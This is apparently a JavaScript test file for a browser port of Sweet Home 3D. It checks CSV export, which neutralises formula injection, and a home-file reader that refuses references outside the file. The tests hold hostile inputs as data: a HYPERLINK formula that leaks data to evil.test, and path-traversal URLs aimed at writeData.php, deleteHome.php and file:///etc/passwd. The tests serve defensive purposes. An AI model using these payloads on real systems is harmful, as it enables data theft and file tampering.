// ComputerFiles (sh3djs/src/ComputerFiles.ts, written for this fork, no Java original): the file names and the CSV text of "Open from computer",
// "Save to computer" and "Export to CSV", the browser's file chooser and download, and the reader of a home file of the computer, which refuses every content
// that is not inside the file. The values are the ones the feature promises (docs/FEATURES.md), not read from the code's output: Sweet Home 3D desktop reads
// a zip with a Home.xml entry named .sh3d (DefaultHomeInputStream.java:266-305 at bb90e71); the CSV columns are the table's (FurnitureTablePanel.js), its separator,
// lengths, prices and percentages are those of Java's furniture export (FurnitureTable.java:1018-1238 at bb90e71; the expected texts were printed by OpenJDK 21 with
// the formats it names: DecimalFormat("#,##0.#") of LengthUnit.java:160, NumberFormat.getPercentInstance() with setMinimumFractionDigits(scale - 2) of
// FurnitureTable.java:2137-2156, the currency instance of FurnitureTable.java:1995-2024);
// a cell that starts with = + - @ TAB or CR is a formula to a spreadsheet (OWASP, "CSV Injection"), so a text cell starting with one gets a leading apostrophe
// and a number is never changed. The same checks run in Chromium in tests/e2e/computer-files.spec.ts.
import test from 'node:test';
import assert from 'node:assert/strict';
import { loadCore } from '../support/core.mjs';
import { zipOf } from '../support/zip-builder.mjs';

/** A minimal document: the elements chooseFile and download make, the body they are appended to, the events they listen to. */
function fakeDocument() {
  const doc = {
    appended: [],
    removed: [],
    body: {
      appendChild(element) { doc.appended.push(element); },
      removeChild(element) { doc.removed.push(element); },
    },
    createElement(tag) {
      return {
        tag, attributes: {}, listeners: {}, clicked: 0, hidden: false, files: null,
        setAttribute(name, value) { this.attributes[name] = value; },
        addEventListener(name, listener) { this.listeners[name] = listener; },
        click() { this.clicked++; },
      };
    },
  };
  return doc;
}

const STUBS = ['asyncXMLHttpRequest', 'blob', 'crypto', 'setTimeout'];
/** A page with the stubs the recorder meets; `withFakeDocument` replaces the harness's document by a fake one (for the file chooser and the download). */
function newPage(withFakeDocument = true) {
  const document = fakeDocument();
  const page = loadCore({ stubs: withFakeDocument ? STUBS : [...STUBS, 'document'], prepare: withFakeDocument ? (context) => { context.document = document; } : undefined });
  page.Locales.setDefault('en');
  return { page, document };
}
const { page, document } = newPage();
const { ComputerFiles } = page;

test('homeNameFromFile drops a home extension of any case and a folder, nothing else', () => {
  assert.equal(ComputerFiles.homeNameFromFile('Casa ñ.sh3d'), 'Casa ñ');
  assert.equal(ComputerFiles.homeNameFromFile('Casa.SH3X'), 'Casa');
  assert.equal(ComputerFiles.homeNameFromFile('dir/Casa.sh3d'), 'Casa');
  assert.equal(ComputerFiles.homeNameFromFile('plan.v2.txt'), 'plan.v2.txt');
  assert.equal(ComputerFiles.homeNameFromFile('.sh3d'), '.sh3d');
});

test('homeFileName: the home name, else the opened file name, else "home", always with .sh3d', () => {
  assert.equal(ComputerFiles.homeFileName('Casa', 'default', undefined), 'Casa.sh3d');
  assert.equal(ComputerFiles.homeFileName('Casa.sh3x', 'default', undefined), 'Casa.sh3d');
  assert.equal(ComputerFiles.homeFileName('default', 'default', 'first'), 'first.sh3d');
  assert.equal(ComputerFiles.homeFileName(null, 'default', 'first.sh3x'), 'first.sh3d');
  assert.equal(ComputerFiles.homeFileName(null, 'default', ''), 'home.sh3d');
  assert.equal(ComputerFiles.homeFileName('', undefined, undefined), 'home.sh3d');
});

test('csvField quotes a field with a tab, a quote or a line break and doubles its quotes; a comma is no separator (a tab is, FurnitureTable.java:1018-1020)', () => {
  assert.equal(ComputerFiles.CSV_SEPARATOR, '\t');
  assert.equal(ComputerFiles.csvField('plain'), 'plain');
  assert.equal(ComputerFiles.csvField('a,b'), 'a,b');
  assert.equal(ComputerFiles.csvField('a\tb'), '"a\tb"');
  assert.equal(ComputerFiles.csvField('say "hi"'), '"say ""hi"""');
  assert.equal(ComputerFiles.csvField('a\nb'), '"a\nb"');
  assert.equal(ComputerFiles.csvField('a\rb'), '"a\rb"');
});

test('neutralizedText prefixes an apostrophe to a text starting with = + - @ TAB or CR, and only to those', () => {
  for (const first of ['=', '+', '-', '@', '\t', '\r']) {
    assert.equal(ComputerFiles.neutralizedText(`${first}SUM(A1)`), `'${first}SUM(A1)`, JSON.stringify(first));
  }
  assert.equal(ComputerFiles.neutralizedText('a=b'), 'a=b');
  assert.equal(ComputerFiles.neutralizedText("'=x"), "'=x");
  assert.equal(ComputerFiles.neutralizedText(''), '');
  assert.equal(ComputerFiles.neutralizedText('Mesa'), 'Mesa');
});

function catalog(name, width = 40) {
  return new page.CatalogPieceOfFurniture(name, null, null, width, 40, 50, 0, true, null, null, [[1, 0, 0], [0, 1, 0], [0, 0, 1]], 0, null, null, 0, 0, 1, false);
}
function pieceOf(name, width) {
  return new page.HomePieceOfFurniture(catalog(name, width));
}

test('furnitureCsv: BOM, titles of the visible columns, a row per piece, groups followed by their pieces', () => {
  const home = new page.Home();
  const group = new page.HomeFurnitureGroup([pieceOf('Silla', 40), pieceOf('Lámpara', 10)], 'Grupo');
  home.addPieceOfFurniture(pieceOf('Mesa, "grande"', 120.456));
  home.addPieceOfFurniture(group);
  home.setFurnitureVisibleProperties(['NAME', 'WIDTH', 'MOVABLE', 'BOGUS']);
  const csv = ComputerFiles.furnitureCsv(home, (column) => `T-${column}`, page.LengthUnit.CENTIMETER, null);
  // 120.456 cm: "120.5" in DecimalFormat("#,##0.#") (LengthUnit.java:160); fields separated by tabs (FurnitureTable.java:1018-1020)
  assert.equal(csv, '\uFEFFT-NAME\tT-WIDTH\tT-MOVABLE\r\n"Mesa, ""grande"""\t120.5\ttrue\r\nGrupo\t40\ttrue\r\nSilla\t40\ttrue\r\nLámpara\t10\ttrue\r\n');
});

test('furnitureCsv neutralises the text cells of each leading character and leaves numbers alone (a negative X, Y and elevation stay numbers)', () => {
  const home = new page.Home();
  const names = ['=1+1', '+1', '-1', '@A1', '\tx', '\rx'];
  names.forEach((name, i) => {
    const piece = pieceOf(name, 40);
    piece.setX(-50 - i);
    piece.setY(-5);
    piece.setElevation(-2.5);
    piece.setDescription('=D');
    home.addPieceOfFurniture(piece);
  });
  home.setFurnitureVisibleProperties(['NAME', 'DESCRIPTION', 'X', 'Y', 'ELEVATION']);
  const csv = ComputerFiles.furnitureCsv(home, (column) => column, page.LengthUnit.CENTIMETER, null);
  const rows = csv.slice(1).split('\r\n');
  assert.equal(rows[0], 'NAME\tDESCRIPTION\tX\tY\tELEVATION');
  // home.getFurniture() order is the order of addition; a tab or a \r in a field is quoted
  assert.equal(rows[1], "'=1+1\t'=D\t-50\t-5\t-2.5");
  assert.equal(rows[2], "'+1\t'=D\t-51\t-5\t-2.5");
  assert.equal(rows[3], "'-1\t'=D\t-52\t-5\t-2.5");
  assert.equal(rows[4], "'@A1\t'=D\t-53\t-5\t-2.5");
  assert.equal(rows[5], "\"'\tx\"\t'=D\t-54\t-5\t-2.5");
  assert.ok(csv.includes('"\'\rx"\t\'=D\t-55\t-5\t-2.5'));
});

test('pieceValue: every column, empty for what a piece lacks and for an unknown column', () => {
  const piece = pieceOf('X', 10);
  const format = page.LengthUnit.CENTIMETER.getFormat();
  const value = (column, currency = null) => ComputerFiles.pieceValue(piece, column, format, currency);
  for (const column of ['CATALOG_ID', 'DESCRIPTION', 'CREATOR', 'LICENSE', 'LEVEL', 'COLOR', 'TEXTURE', 'PRICE', 'VALUE_ADDED_TAX_PERCENTAGE', 'VALUE_ADDED_TAX', 'PRICE_VALUE_ADDED_TAX_INCLUDED', 'MODEL_SIZE', 'NOPE']) {
    assert.equal(value(column), '', column);
  }
  assert.equal(value('NAME'), 'X');
  for (const [column, expected] of [['WIDTH', '10'], ['DEPTH', '40'], ['HEIGHT', '50'], ['X', '5'], ['Y', '20'], ['ELEVATION', '0'], ['ANGLE', '0'],
    ['MOVABLE', 'true'], ['DOOR_OR_WINDOW', 'false'], ['VISIBLE', 'true']]) {
    assert.equal(value(column), expected, column);
  }
  piece.setColor(0xFF00AA);
  assert.equal(value('COLOR'), '#FF00AA');
  piece.setColor(0x0000AA);
  assert.equal(value('COLOR'), '#0000AA');
  const level = new page.Level('Planta -1', 0, 12, 250);
  piece.setLevel(level);
  assert.equal(value('LEVEL'), 'Planta -1');
  piece.setTexture(new page.HomeTexture(new page.CatalogTexture('Roble', new page.URLContent('https://x.test/a.png'), 10, 10)));
  assert.equal(value('TEXTURE'), 'Roble');
  piece.setPrice(new page.BigDecimal('12.50'));
  piece.setValueAddedTaxPercentage(new page.BigDecimal('0.25'));
  // no currency known: the plain digits; with one, the currency format of the default locale (en: "€12.50", FurnitureTable.java:1995-2024)
  assert.equal(value('PRICE'), '12.50');
  assert.equal(value('VALUE_ADDED_TAX_PERCENTAGE'), '25%');
  assert.equal(value('VALUE_ADDED_TAX'), '3.13');
  assert.equal(value('PRICE_VALUE_ADDED_TAX_INCLUDED'), '15.63');
  assert.equal(value('PRICE', 'EUR'), '€12.50');
  assert.equal(value('VALUE_ADDED_TAX', 'EUR'), '€3.13');
  piece.setCurrency('USD');
  assert.equal(value('PRICE', 'EUR'), '$12.50', 'the piece\'s own currency first');
  piece.setModelSize(139580);
  assert.equal(value('MODEL_SIZE'), '140');
  piece.setModelSize(0);
  assert.equal(value('MODEL_SIZE'), '');
});

test('final fix 2, N2: a currency text of a home file that is not an ISO code is ignored (the default currency, as Java ignores an invalid code, FurnitureTable.java:2007-2013 at bb90e71): no formula reaches a price cell', () => {
  const piece = pieceOf('X', 10);
  const format = page.LengthUnit.CENTIMETER.getFormat();
  piece.setPrice(new page.BigDecimal('12.50'));
  const value = (column, defaultCurrency) => ComputerFiles.pieceValue(piece, column, format, defaultCurrency);
  for (const bad of ['=HYPERLINK("http://evil.test/?leak","click")&', '+1+cmd', '-1', '@SUM(A1)', 'eur', 'EURO', 'EU', '', 'E1R', '\u00c9UR']) {
    piece.setCurrency(bad);
    assert.equal(value('PRICE', 'EUR'), '€12.50', JSON.stringify(bad));
    assert.equal(value('PRICE', null), '12.50', 'no valid currency at all: the digits ' + JSON.stringify(bad));
    assert.equal(value('PRICE', '=1+1'), '12.50', 'a bad default currency too');
  }
  for (const [code, text] of [['EUR', '€12.50'], ['USD', '$12.50']]) {
    piece.setCurrency(code);
    assert.equal(value('PRICE', 'GBP'), text, code);
  }
  assert.ok(ComputerFiles.isCurrencyCode('EUR') && !ComputerFiles.isCurrencyCode(null));
});

test('final fix 2, N2: Export to CSV writes the default currency in the price cells of a piece with a formula for a currency', () => {
  const home = new page.Home();
  for (const currency of ['=HYPERLINK("http://evil.test/?leak","click")&', '+1+cmd', 'USD']) {
    const piece = pieceOf('Mesa', 40);
    piece.setPrice(new page.BigDecimal('10'));
    piece.setCurrency(currency);
    home.addPieceOfFurniture(piece);
  }
  home.setFurnitureVisibleProperties(['PRICE']);
  const rows = ComputerFiles.furnitureCsv(home, (column) => column, page.LengthUnit.CENTIMETER, 'EUR').slice(1).split('\r\n');
  assert.deepEqual(rows.slice(1, 4), ['€10.00', '€10.00', '$10.00']);
});

test('final fix 2, N2: the price cells of the CSV are neutralized too, but a negative amount is a number', () => {
  assert.equal(ComputerFiles.neutralizedAmount('=1+1'), "'=1+1");
  assert.equal(ComputerFiles.neutralizedAmount('+1'), "'+1");
  assert.equal(ComputerFiles.neutralizedAmount('@x'), "'@x");
  assert.equal(ComputerFiles.neutralizedAmount('-cmd'), "'-cmd");
  assert.equal(ComputerFiles.neutralizedAmount('-12.50'), '-12.50');
  assert.equal(ComputerFiles.neutralizedAmount('-$12.50'), '-$12.50');
  assert.equal(ComputerFiles.neutralizedAmount('-12,50 €'), '-12,50 €');
  assert.equal(ComputerFiles.neutralizedAmount('-CHF 12.50'), '-CHF 12.50');
  assert.equal(ComputerFiles.neutralizedAmount('-cmd|x'), "'-cmd|x");
  assert.equal(ComputerFiles.neutralizedAmount('€12.50'), '€12.50');
});

test('final review B, minor 1: the tax percentage is written as Java\'s table shows it (7%, never the double\'s 7.000000000000001), with the fractions its scale holds beyond the hundredths, in the default locale', () => {
  // OpenJDK 21, NumberFormat.getPercentInstance() + setMinimumFractionDigits(scale - 2) (FurnitureTable.java:2137-2156): en-US and es-ES (a no-break space before "%")
  const cases = [['0.07', '7%', '7\u00a0%'], ['0.029', '2.9%', '2,9\u00a0%'], ['0.055', '5.5%', '5,5\u00a0%'], ['0.21', '21%', '21\u00a0%'], ['0.1', '10%', '10\u00a0%'], ['1.5', '150%', '150\u00a0%'], ['0', '0%', '0\u00a0%']];
  for (const [percentage, en, es] of cases) {
    assert.equal(ComputerFiles.percentText(new page.BigDecimal(percentage)), en, percentage);
  }
  page.Locales.setDefault('es_ES');
  try {
    for (const [percentage, , es] of cases) {
      assert.equal(ComputerFiles.percentText(new page.BigDecimal(percentage)), es, percentage);
    }
    // a locale the browser refuses, and no locale at all: the digits and "%", as Java's en-US
    page.Locales.setDefault('!!');
    for (const [percentage, en] of cases) {
      assert.equal(ComputerFiles.percentText(new page.BigDecimal(percentage)), en, percentage);
    }
    page.Locales.setDefault('');
    const navigatorBefore = page.navigator;
    page.navigator = { language: '!' };
    try {
      assert.equal(page.Locales.getDefault(), null);
      assert.equal(ComputerFiles.percentText(new page.BigDecimal('0.029')), '2.9%');
    } finally {
      page.navigator = navigatorBefore;
    }
  } finally {
    page.Locales.setDefault('en');
  }
});

test('the lengths are in the unit\'s own format for a metric unit and decimal feet, else in decimal inches, as Java\'s export (FurnitureTable.java:1087-1094); es writes the decimal comma', () => {
  const { LengthUnit } = page;
  for (const unit of [LengthUnit.CENTIMETER, LengthUnit.MILLIMETER, LengthUnit.METER, LengthUnit.FOOT_DECIMALS]) {
    assert.equal(ComputerFiles.csvLengthFormat(unit), unit.getFormat(), unit.name());
  }
  for (const unit of [LengthUnit.INCH, LengthUnit.INCH_FRACTION, LengthUnit.INCH_DECIMALS]) {
    assert.equal(ComputerFiles.csvLengthFormat(unit), LengthUnit.INCH_DECIMALS.getFormat(), unit.name());
  }
  const home = new page.Home();
  const piece = pieceOf('Mesa', 1234.5);
  piece.setX(0.35);
  home.addPieceOfFurniture(piece);
  home.setFurnitureVisibleProperties(['WIDTH', 'X']);
  // OpenJDK 21, DecimalFormat("#,##0.#") (LengthUnit.java:160) of the floats: en 1,234.5 and 0.3 (0.35f is below 0.35), es 1.234,5 and 0,3
  assert.equal(ComputerFiles.furnitureCsv(home, (column) => column, LengthUnit.CENTIMETER, null), '\uFEFFWIDTH\tX\r\n1,234.5\t0.3\r\n');
  page.Locales.setDefault('es');
  try {
    assert.equal(ComputerFiles.furnitureCsv(home, (column) => column, LengthUnit.CENTIMETER, null), '\uFEFFWIDTH\tX\r\n1.234,5\t0,3\r\n');
  } finally {
    page.Locales.setDefault('en');
  }
});

test('chooseFile: the chosen file goes to the callback; a cancel, no file and a missing list call nothing; the input is always removed', () => {
  const chosen = [];
  const before = document.appended.length;
  ComputerFiles.chooseFile('.sh3d,.sh3x', (file) => chosen.push(file));
  const input = document.appended[before];
  assert.equal(input.tag, 'input');
  assert.equal(input.hidden, true);
  assert.deepEqual(input.attributes, { type: 'file', accept: '.sh3d,.sh3x' });
  assert.equal(input.clicked, 1);
  const removedBefore = document.removed.length;
  input.files = [{ name: 'a.sh3d' }];
  input.listeners.change();
  assert.deepEqual(chosen, [{ name: 'a.sh3d' }]);
  assert.equal(document.removed.length, removedBefore + 1);
  input.files = [];
  input.listeners.change();
  input.files = null;
  input.listeners.change();
  assert.equal(chosen.length, 1);
  input.listeners.cancel();
  assert.equal(document.removed.length, removedBefore + 4);
});

test('download: a hidden link with the file name and an object URL is clicked, then removed and revoked after half a second', () => {
  const { page, document } = newPage();
  const blob = new page.Blob(['x']);
  page.ComputerFiles.download(blob, 'Casa ñ.sh3d');
  const link = document.appended[0];
  assert.equal(link.tag, 'a');
  assert.equal(link.hidden, true);
  assert.equal(link.attributes.download, 'Casa ñ.sh3d');
  assert.ok(link.attributes.href.startsWith('blob:'));
  assert.equal(link.clicked, 1);
  assert.equal(document.removed.length, 0);
  assert.equal(page.timers.length, 1);
  assert.equal(page.timers[0][1], 500);
  page.timers[0][0]();
  assert.deepEqual(document.removed, [link]);
});

// ---- the reader: what a home file may refer to
const PREFIX = 'https://editor.test/lib/resources/';
const HOME_PIECE = (icon, model) => `<?xml version='1.0'?><home version='7400' name='h'><pieceOfFurniture id='p1' name='P' icon='${icon}' model='${model}' x='0' y='0' width='60' depth='60' height='60'/></home>`;

/** Reads a home file made of the given Home.xml (and entries) with the recorder of the computer's files: { home, error, requested }. */
async function read(xml, entries = []) {
  const { page } = newPage(false);
  const url = 'https://editor.test/file.sh3d';
  page.xhr.files.set(url, zipOf([{ name: 'Home.xml', data: Buffer.from(xml) }, ...entries]));
  const result = { home: null, error: null };
  new page.ComputerFileRecorder({}, PREFIX).readHome(url, { homeLoaded: (home) => { result.home = home; }, homeError: (error) => { result.error = error; } });
  for (let round = 0; round < 12; round++) {
    await new Promise((resolve) => setImmediate(resolve));
    page.xhr.flush();
  }
  result.requested = page.xhr.created.map((request) => request.url ?? request.openedUrl).filter(Boolean);
  return result;
}

test('a home file may refer to its own entries and to the catalogue resources of the page', async () => {
  const entries = [{ name: 'icon.png', data: Buffer.from('i') }, { name: 'model.obj', data: Buffer.from('m') }];
  const own = await read(HOME_PIECE('icon.png', 'model.obj'), entries);
  assert.equal(own.error, null);
  assert.equal(own.home.getFurniture()[0].getName(), 'P');
  assert.ok(own.requested.includes('https://editor.test/file.sh3d'), 'the harness records the requests it answers');
  const catalogue = await read(HOME_PIECE(`${PREFIX}models/bath.png`, `jar:${PREFIX}models/bath.zip!/bath.obj`));
  assert.equal(catalogue.error, null);
  assert.equal(catalogue.home.getFurniture().length, 1);
  // a "!/" inside a jar entry name (an entry name is no URL: the archive is what is fetched), a "?" after the file name stay inside the catalogue
  for (const url of [`jar:${PREFIX}models/bath.zip!/a!/b.obj`, `${PREFIX}models/bath.png?v=2`,
    `jar:${PREFIX}x!/../../../writeData.php`, `${PREFIX}x.png#/../../writeData.php`]) {
    const ok = await read(HOME_PIECE(url, `jar:${PREFIX}models/bath.zip!/bath.obj`));
    assert.equal(ok.error, null, url);
  }
  // a dot segment that stays inside the catalogue is the catalogue
  const inside = await read(HOME_PIECE(`${PREFIX}models/../models/bath.png`, 'model.obj'), entries);
  assert.equal(inside.error, null);
});

test('a home file that refers to anything else is refused when it is read, and nothing is requested for the contents', async () => {
  const outside = [
    'https://editor.test/writeData.php?path=../../victim',
    'https://editor.test/deleteHome.php?home=Victim',
    'https://other.test/lib/resources/x.png',
    'https://editor.test/lib/resources/../../writeData.php?path=x',
    'https://editor.test/lib/resources/%2e%2e/writeData.php',
    'https://editor.test/lib/resources/..%2fwriteData.php/../../x',
    'jar:https://editor.test/writeData.php?path=x!/a.obj',
    'jar:jar:https://editor.test/lib/resources/a.zip!/a.obj',
    'http://',
    'file:///etc/passwd',
    // the review's attacks: a "!/" in a URL that is not a jar: one is no archive cut, the browser fetches the whole URL and resolves the dot segments after it
    'https://editor.test/lib/resources/x!/../../../writeData.php?path=Victim.sh3x',
    'https://editor.test/lib/resources/x!/../../../deleteHome.php?home=Victim',
    'https://editor.test/lib/resources/!/../../../../other',
    'JAR:https://editor.test/lib/resources/x!/../../../writeData.php',
    // encoded slashes and backslashes, any case, twice encoded too: a server may decode them before it resolves ".."
    'https://editor.test/lib/resources/..%2f..%2fwriteData.php?path=x',
    'https://editor.test/lib/resources/..%2F..%2FwriteData.php',
    'https://editor.test/lib/resources/..%5c..%5cwriteData.php',
    'https://editor.test/lib/resources/..%5C..%5CwriteData.php',
    'https://editor.test/lib/resources/..%252f..%252fwriteData.php',
    'https://editor.test/lib/resources/..\\..\\writeData.php',
    'jar:https://editor.test/lib/resources/..%2f..%2fwriteData.php!/a.obj',
    // a ";" or a "?" never changes where the path is (a "#" part is never sent to a server: accepted above)
    'https://editor.test/writeData.php;/lib/resources/x.png',
    // final review A, I3: a ";" in the path, plain or encoded: the browser keeps "..;" as a segment, a server that reads path parameters (Tomcat, Jetty) as ".."
    'https://editor.test/lib/resources/x/..;/..;/writeData.php?path=v16',
    'https://editor.test/lib/resources/..;/deleteHome.php?home=Victim',
    'https://editor.test/lib/resources/x/..%3b/..%3B/writeData.php',
    'jar:https://editor.test/lib/resources/x/..;/..;/writeData.php!/a.obj',
    'https://editor.test/lib/resources/models/bath.png;x',
    'https://editor.test/writeData.php?/lib/resources/x.png',
    'https://editor.test/lib/resources/../writeData.php?x=/lib/resources/',
    'https://editor.test/lib/resourcesX/x.png',
    'https://editor.test@other.test/lib/resources/x.png',
    'https://other.test/x?https://editor.test/lib/resources/',
    'blob:https://editor.test/uuid',
    'localstorage://x',
  ];
  for (const url of outside) {
    for (const [icon, model] of [[url, 'model.obj'], ['icon.png', url]]) {
      const { home, error, requested } = await read(HOME_PIECE(icon, model), [{ name: 'icon.png', data: Buffer.from('i') }, { name: 'model.obj', data: Buffer.from('m') }]);
      assert.equal(home, null, url);
      assert.match(String(error.message), /outside itself/, url);
      assert.deepEqual(requested.filter((requestUrl) => requestUrl !== 'https://editor.test/file.sh3d'), [], url);
    }
  }
});

test('a content attribute the element does not have is no content, and nothing is refused', () => {
  const { page } = newPage(false);
  const handler = new page.ComputerFileRecorder({}, PREFIX).getHomeXMLHandler();
  assert.equal(handler.parseContent('pieceOfFurniture', new Map(), 'icon'), null);
});

test('a home file may refer to what the backend stores by its content, and to nothing else of the backend', () => {
  const { page } = newPage(false);
  const stored = 'https://editor.test/render/recursos/';
  const handler = new page.ComputerFileRecorder({}, PREFIX, stored).getHomeXMLHandler();
  const parse = (url) => handler.parseContent('texture', new Map([['image', url]]), 'image');
  const name = `${'a1'.repeat(32)}.jpg`;
  assert.equal(parse(stored + name).getURL(), stored + name);
  assert.equal(parse(`jar:${stored}${name}!/a/model.obj`).getJAREntryName(), 'a/model.obj');
  assert.equal(parse(`https://editor.test/render-editor/../render/recursos/${name}`).getURL(), `https://editor.test/render-editor/../render/recursos/${name}`);
  for (const url of [stored, `${stored}nota.jpg`, `${stored}${name}/../../salir`, `${stored}${name}?x=1`, `${stored}${name}#x`, `${stored}../disenos/${name}`,
    `https://other.test/render/recursos/${name}`, `${stored}..%2f${name}`]) {
    assert.throws(() => parse(url), /outside itself/, url);
  }
  const without = new page.ComputerFileRecorder({}, PREFIX).getHomeXMLHandler();
  assert.throws(() => without.parseContent('texture', new Map([['image', stored + name]]), 'image'), /outside itself/);
});
